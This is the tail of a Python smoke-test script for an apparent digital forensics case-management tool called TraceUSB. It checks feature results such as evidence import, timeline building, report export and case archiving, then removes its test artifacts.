            or not scenario_verify_no_active_case_pollution
            or not trace003_expected_complex_blocker
            or trace003_verify.get("status") != "passed"
            or not trace003_required_source_types_present
            or not trace003_nat_ambiguity_blocker
            or not trace003_nat_no_confirmed_downstream_edge
            or not trace003_web_hypothesis_not_confirmed
            or not trace003_linux_hypothesis_not_confirmed
            or not trace003_web_event_in_timeline
            or not trace003_linux_event_in_timeline
            or not trace003_no_confirmed_compromise
            or not trace003_cleanup_completed
            or not trace003_no_active_case_pollution
            or not human_field_expected_unresolved
            or human_field_verify.get("status") != "passed"
            or not human_field_golden_12_of_12
            or not human_field_verify.get("unresolved_attribution_terminal")
            or not human_field_verify.get("no_confirmed_source_host")
            or not human_field_verify.get("durable_reopen_can_continue")
            or not human_field_verify.get("review_final_boundary_passed")
            or not human_field_verify.get("query_refinement_durable")
            or not human_field_verify.get("cleanup_completed")
            or not human_field_no_active_case_pollution
            or not human_field_no_llm_or_command
            or "192.168.50.23" not in nat_trace_hosts
            or nat_trace["committed"]
            or len(log_import["sha256"]) != 64
            or log_import["raw_preview"].get("format") != "csv"
            or len(log_import["ioc_summary"].get("ipv4", [])) < 1
            or not rel_path_under_case_subdir(
                home,
                args.case_id,
                log_import["stored_rel_path"],
                "evidence/raw",
            )
            or log_import["evidence_id"] not in evidence_read_ids
            or not upload_evidence_id_present
            or upload_sha256_len != 64
            or not upload_stored_rel_under_cases
            or not upload_source_rel_under_imports
            or not upload_ioc_summary_present
            or not upload_raw_preview_present
            or not upload_audit_present
            or upload_import["evidence_id"] not in evidence_read_ids
            or len(bundle_import["imported"]) < 2
            or len(bundle_import["skipped"]) < 1
            or not bundle_manifest_exists
            or not bundle_manifest_rel_under_imports
            or not bundle_evidence_ids_present
            or not bundle_evidence_under_case
            or not bundle_audit_present
            or not bundle_no_graph_task_side_effect
            or mapping_schema.get("canonical_schema_version") != "v1"
            or "firewall_log" not in mapping_schema.get("source_types", {})
            or mapping_suggest_status != 200
            or not mapping_suggest_has_source_type
            or not mapping_suggest_confidence_present
            or not mapping_suggest_column_map_present
            or not mapping_suggest_no_side_effect
            or not mapping_suggest_non_vendor_warning
            or not mapping_suggest_preview_apply_gate
            or builtin_mapping_template_count < 3
            or not builtin_mapping_template_has_firewall_generic
            or not builtin_mapping_template_labeled_generic
            or not builtin_mapping_template_verified_vendor_false
            or not builtin_mapping_template_has_sample_basis
            or not builtin_mapping_template_prefill_requires_manual_apply
            or mapping_preview["missing_required_fields"] != []
            or not mapping_wizard_regex_extract_works
            or not mapping_wizard_split_part_works
            or not mapping_wizard_merge_works
            or not mapping_wizard_value_map_works
            or not mapping_wizard_transform_preview_present
            or not mapping_wizard_transform_warnings_present
            or not mapping_wizard_transforms_in_profile
            or not mapping_wizard_transforms_in_audit
            or not mapping_wizard_normalized_source_lineage
            or not mapping_wizard_not_vendor_certified
            or not mapping_wizard_no_graph_task_command_side_effect
            or not mapping_template_list_has_saved
            or not mapping_template_has_no_source_evidence
            or not mapping_template_audit_present
            or not mapping_normalized_artifact_exists
            or not mapping_normalized_rel_under_derived
            or not mapping_profile_artifact_exists
            or not mapping_profile_rel_under_config
            or not mapping_normalized_has_source_lineage
            or "192.168.50.23" not in nat_trace_after_import_hosts
            or not nat_trace_on_mapped_log_matches_expected
            or not mapping_audit_present
            or not mapping_does_not_create_evidence_record
            or event_parse.get("event_count", 0) < 1
            or not event_parse_artifact_exists
            or (
                evtx_smoke_required
                and (
                    evtx_parse.get("status") != "parsed"
                    or evtx_conversion_payload.get("status") != "converted"
                    or not evtx_converted_artifact_exists
                    or not evtx_parse_artifact_exists
                    or not evtx_timeline_has_event_level_entry
                    or not evtx_event_has_evidence_id
                )
            )
            or not timeline_event_level_entries
            or not timeline_event_time_distinct_from_record_time
            or not event_entry_has_evidence_id
            or len(timeline_event_level_entries)
            != len(timeline_repeat_event_level_entries)
            or recommendations["status"] != "generated"
            or len(recommendations["confirmed_facts"]) < 1
            or not recommendations_json_exists
            or not recommendations_markdown_exists
            or not recommendations_abs_paths_under_cases
            or not recommendations_abs_paths_under_home
            or not recommendations_rel_paths_under_cases
            or not recommendations_has_fake_judgment
            or not recommendations_has_fake_command
            or len(recommendations["evidence_refs"]) < 1
            or not recommendations_has_expected_evidence_ref
            or recommendations_has_invalid_json_warning
            or task_transition["task"]["status"] != "ready"
            or task_transition["task"]["blocker_reason"] != ""
            or not Path(progress_artifact["abs_path"]).is_file()
            or not rel_path_under_case_subdir(
                home,
                args.case_id,
                progress_artifact["rel_path"],
                "reports/progress-notes",
            )
            or loop_result["status"] != "stopped"
            or len(loop_result["evidence_ids"]) < 1
            or len(loop_run_command_steps) < 1
            or first_loop_run_command_text != "echo TraceUSB agent loop smoke"
            or not ai_context_packet
            or not rel_path_under_case_subdir(
                home,
                args.case_id,
                ai_context_rel_path,
                "ai/context",
            )
            or len(str(ai_context_packet.get("sha256", ""))) != 64
            or not ai_context_file_path.is_file()
            or not ai_context_audit_present
            or not ai_context_steps
            or not ai_context_reason_advisory
            or not ai_context_list_has_context
            or ai_context_detail.get("context_id") != ai_context_packet.get("context_id")
            or not ai_context_no_graph_task_side_effect
            or not notebook_has_status_summary
            or not notebook_has_recent_ai_context
            or not notebook_has_next_tasks
            or not notebook_has_timeline_highlights
            or not notebook_workflow_guidance_present
            or not notebook_workflow_guidance_has_next_action
            or not notebook_workflow_guidance_advisory_not_confirmed
            or not notebook_workflow_guidance_requires_explicit_action
            or not notebook_operator_checklist_present
            or not notebook_operator_checklist_has_manual_readiness
            or not notebook_operator_checklist_has_evidence_intake
            or not notebook_operator_checklist_has_navigation_hints
            or not notebook_operator_checklist_advisory_not_confirmed
            or not notebook_task_draft_requires_explicit_create
            or not notebook_advisory_not_confirmed
            or not notebook_no_side_effect_on_read
            or not request_pack_md_exists
            or not request_pack_json_exists
            or not request_pack_has_blocker_item
            or not request_pack_items_have_source_ref
            or not request_pack_audit_present
            or not request_pack_no_llm_call
            or not request_pack_advisory_not_confirmed
            or not request_pack_no_graph_task_side_effect
            or not reply_evidence_id
            or not blocker_link_artifact_exists
            or not blocker_link_audit_present
            or not blocker_link_resume_hint_present
            or not blocker_recovery_resume_then_blocker_cleared
            or not reply_not_auto_resumed
            or not reply_advisory_not_confirmed
            or not blocker_link_no_graph_command_side_effect
            or web_log_import.get("evidence_id") not in evidence_read_ids
            or auth_log_import.get("evidence_id") not in evidence_read_ids
            or not web_log_suspicious_uri_flagged
            or not auth_failure_burst_flagged
            or not web_auth_correlation_present
            or not web_log_analysis_artifact_exists
            or not web_log_analysis_audit_present
            or not web_event_in_timeline
            or not web_event_has_evidence_id
            or not web_log_no_confirmed_fact
            or not web_log_analysis_no_graph_task_command_side_effect
            or linux_process_import.get("evidence_id") not in evidence_read_ids
            or linux_network_import.get("evidence_id") not in evidence_read_ids
            or linux_cron_import.get("evidence_id") not in evidence_read_ids
            or linux_systemd_import.get("evidence_id") not in evidence_read_ids
            or not linux_suspicious_process_flagged
            or not linux_suspicious_network_flagged
            or not linux_persistence_flagged
            or not linux_auth_failure_burst_flagged
            or not linux_triage_artifact_exists
            or not linux_triage_audit_present
            or not linux_event_in_timeline
            or not linux_event_has_evidence_id
            or not linux_triage_no_confirmed_fact
            or not linux_suspicious_is_hypothesis
            or not linux_triage_no_graph_task_command_side_effect
            or evidence_bundle_status != 200
            or not evidence_bundle_manifest_json_exists
            or not evidence_bundle_manifest_md_exists
            or not evidence_bundle_zip_exists
            or len(evidence_bundle.get("zip_sha256", "")) != 64
            or not evidence_bundle_contains_final_report
            or not evidence_bundle_contains_audit_export
            or not evidence_bundle_contains_derived_artifact
            or not evidence_bundle_items_have_sha256
            or not evidence_bundle_manifest_only_raw_evidence
            or not evidence_bundle_rel_under_exports
            or not evidence_bundle_audit_present
            or not evidence_bundle_no_credential_leak
            or not evidence_bundle_no_graph_task_command_side_effect
            or not evidence_bundle_history_has_export
            or not evidence_bundle_history_ready
            or not evidence_bundle_history_zip_sha256_matches_export
            or not evidence_bundle_history_manifest_readable
            or not evidence_bundle_history_path_bounded
            or not evidence_bundle_history_no_side_effect
            or not investigation_handoff_schema_v1
            or not investigation_handoff_export_audit_present
            or not investigation_handoff_history_ready
            or not investigation_handoff_continuation_readiness_review_required
            or not investigation_handoff_history_path_bounded
            or not investigation_handoff_download_sha256_matches_export
            or not investigation_handoff_fixed_seven_members
            or not investigation_handoff_component_hashes_valid
            or not investigation_handoff_contains_complete_case_archive
            or not investigation_handoff_restored_evidence_bytes_exact
            or not investigation_handoff_restored_command_output_exact
            or not investigation_handoff_restored_paths_rewritten
            or not investigation_handoff_restored_audit_authority_valid
            or not investigation_handoff_restore_case_removed_before_archive
            or not investigation_handoff_no_llm_or_command_execution
            or not case_archive_manifest_json_exists
            or not case_archive_manifest_md_exists
            or not case_archive_zip_exists
            or len(str(case_archive.get("zip_sha256", ""))) != 64
            or not case_archive_contains_case_db
            or not case_archive_contains_raw_evidence
            or not case_archive_contains_command_output
            or not case_archive_no_config_or_env
            or not case_archive_audit_present
            or not case_archive_list_has_entry
            or not case_archive_list_sha256_present
            or not case_archive_list_file_count_present
            or not case_archive_list_zip_sha256_matches_export
            or not case_archive_list_manifest_readable
            or not case_archive_list_no_side_effect
            or not case_archive_list_path_bounded
            or not case_restore_paths_recomputed
            or not case_restore_evidence_chain_intact
            or not case_restore_command_outputs_readable
            or not case_restore_audit_present
            or not case_archive_no_llm_call
            or not case_archive_no_command_execution
            or not case_archive_no_graph_task_command_side_effect
            or investigation_review_status != 200
            or not investigation_review_json_exists
            or not investigation_review_md_exists
            or not investigation_review_has_graph_path
            or not investigation_review_has_timeline
            or not investigation_review_confirmed_hypothesis_separated
            or not investigation_review_items_have_evidence_id
            or not investigation_review_no_image_render
            or not investigation_review_no_credential_leak
            or not investigation_review_advisory_not_confirmed
            or not investigation_review_audit_present
            or not investigation_review_no_graph_task_command_side_effect
            or investigation_review_consumer_status != 200
            or not investigation_review_consumer_projection_valid
            or not investigation_review_consumer_artifacts_revalidated
            or not investigation_review_consumer_no_raw_or_secret
            or not investigation_review_consumer_read_only
            or quick_triage["status"] not in {"completed", "partial"}
            or len(quick_triage["steps"]) < 1
            or not quick_triage_command_ids
            or quick_triage["manifest_evidence_id"] not in evidence_read_ids
            or not quick_triage_command_ids.issubset(commands_read_ids)
            or len(persistence_preview["matches"]) < 1
            or len(persistence_preview["hypotheses"]) < 1
            or not persistence_commit["committed"]
            or len(persistence_commit["created_edge_ids"]) < 1
            or len(persistence_edge_ids) < 1
            or not persistence_edges_have_evidence
            or not persistence_expected_edges_present
            or not persistence_repeat_graph_stable
            or not persistence_heuristic_not_confirmed
            or len(persistence_traceability_supporting_evidence) < 1
            or not triage_correlation["committed"]
            or len(triage_correlation["matches"]) < 1
            or len(correlation_edge_ids) < 1
            or not correlation_edges_have_evidence
            or not triage_correlation_expected_edges_present
            or not triage_correlation_repeat_graph_stable
            or traceability_anchor_id != traceability_edge_id
            or len(traceability_supporting_evidence) < 1
            or len(traceability_confirmed_facts) < 1
            or not isinstance(traceability_hypotheses, list)
            or not traceability.get("deterministic_explanation")
            or not traceability_supporting_evidence_complete
            or not traceability_key_counts_stable
            or len(timeline_events) < 1
            or not timeline_sorted
            or not timeline_has_persistence_commit
            or not timeline_has_triage_correlation_commit
            or not timeline_has_evidence_refs
            or not timeline_repeat_count_stable
            or not final_draft_exists
            or not final_draft_rel_path_under_reports
            or not final_draft_has_sections
            or not final_draft_confirmed_has_evidence
            or not final_draft_finance_updater_not_confirmed
            or not final_draft_audit_present
            or report_polish_schema_version != "traceusb.final_report.v2"
            or not report_polish_report_id_present
            or not report_polish_variant_full
            or not report_polish_variant_brief
            or not report_polish_brief_shorter
            or not report_polish_front_matter_present
            or not report_polish_evidence_appendix_structured
            or not report_polish_confirmed_evidence_gated
            or not report_polish_hypotheses_not_confirmed
            or not report_polish_audit_variant_present
            or not report_polish_no_image_render
            or not report_polish_no_llm_call
            or not report_polish_no_credential_leak
            or not final_draft_docx_exists
            or not final_draft_docx_rel_path_under_reports
            or len(final_draft_docx["sha256"]) != 64
            or not final_draft_docx_has_evidence_reference
            or not final_draft_docx_has_required_ooxml
            or not final_draft_docx_audit_present
            or not final_draft_pdf_exists
            or not final_draft_pdf_rel_path_under_reports
            or len(final_draft_pdf["sha256"]) != 64
            or not final_draft_pdf_has_pdf_magic
            or not final_draft_pdf_has_evidence_reference
            or not final_draft_pdf_audit_present
            or audit_export["count"] < 1
            or not audit_export_json_exists
            or not audit_export_md_exists
            or not audit_export_json_rel_path_under_exports
            or not audit_export_md_rel_path_under_exports
            or not audit_export_json_count_matches
            or not audit_export_json_excludes_self
            or not audit_export_audit_present
            or task_status_by_id.get("TASK-SCENARIO-HOST-TRIAGE-WIN-FIN-023") != "completed"
            or command["exit_code"] != 0
            or not artifact_view_command_stdout_readable
            or not artifact_view_command_stderr_readable
            or not artifact_view_command_evidence_readable
            or not artifact_view_evidence_readable
            or not artifact_view_bounded_offset_works
            or not artifact_view_path_traversal_rejected
            or not artifact_view_binary_returns_metadata
            or not artifact_view_no_side_effect
            or case_read["case_id"] != args.case_id
            or case_status["case"]["case_id"] != args.case_id
            or case_status["summary_counts"]["evidence"] < 1
            or case_status["summary_counts"]["tasks"] < 1
            or case_status["summary_counts"]["commands"] < 1
            or "EV-" not in case_status["progress_note_markdown"]
            or len(case_status["task_groups"]) < 1
            or len(graph_read["nodes"]) < 1
            or len(graph_read["edges"]) < 1
            or len(evidence_read["evidence"]) < 1
            or len(tasks_read["tasks"]) < 1
            or not loop_command_ids.issubset(commands_read_ids)
            or command_id not in commands_read_ids
            or len(audit_read["audit_events"]) < 1
        ):
            return 1
        if (
            not checks["command_abs_paths_exist"]
            or not command_abs_paths_under_cases
            or not command_rel_paths_under_cases
        ):
            return 1
        return 0
    finally:
        if process is not None:
            launcher.terminate_backend_process(process)
        restore_runtime_settings_snapshot(runtime_settings_file, runtime_settings_snapshot)
        if not args.keep_case:
            remove_smoke_investigation_handoff_export(
                home,
                args.case_id,
                investigation_handoff_probe,
                owned_by_this_run=smoke_case_owned,
            )
            remove_smoke_case_archive_export(
                home,
                args.case_id,
                investigation_handoff_archive_cleanup,
                owned_by_this_run=smoke_case_owned,
            )
            remove_smoke_case_archive_export(
                home,
                args.case_id,
                case_archive_probe,
                owned_by_this_run=smoke_case_owned,
            )
            remove_smoke_restore_tmp(home, owned_by_this_run=smoke_case_owned)
            remove_smoke_case(home, args.case_id, owned_by_this_run=smoke_case_owned)


if __name__ == "__main__":
    raise SystemExit(main())
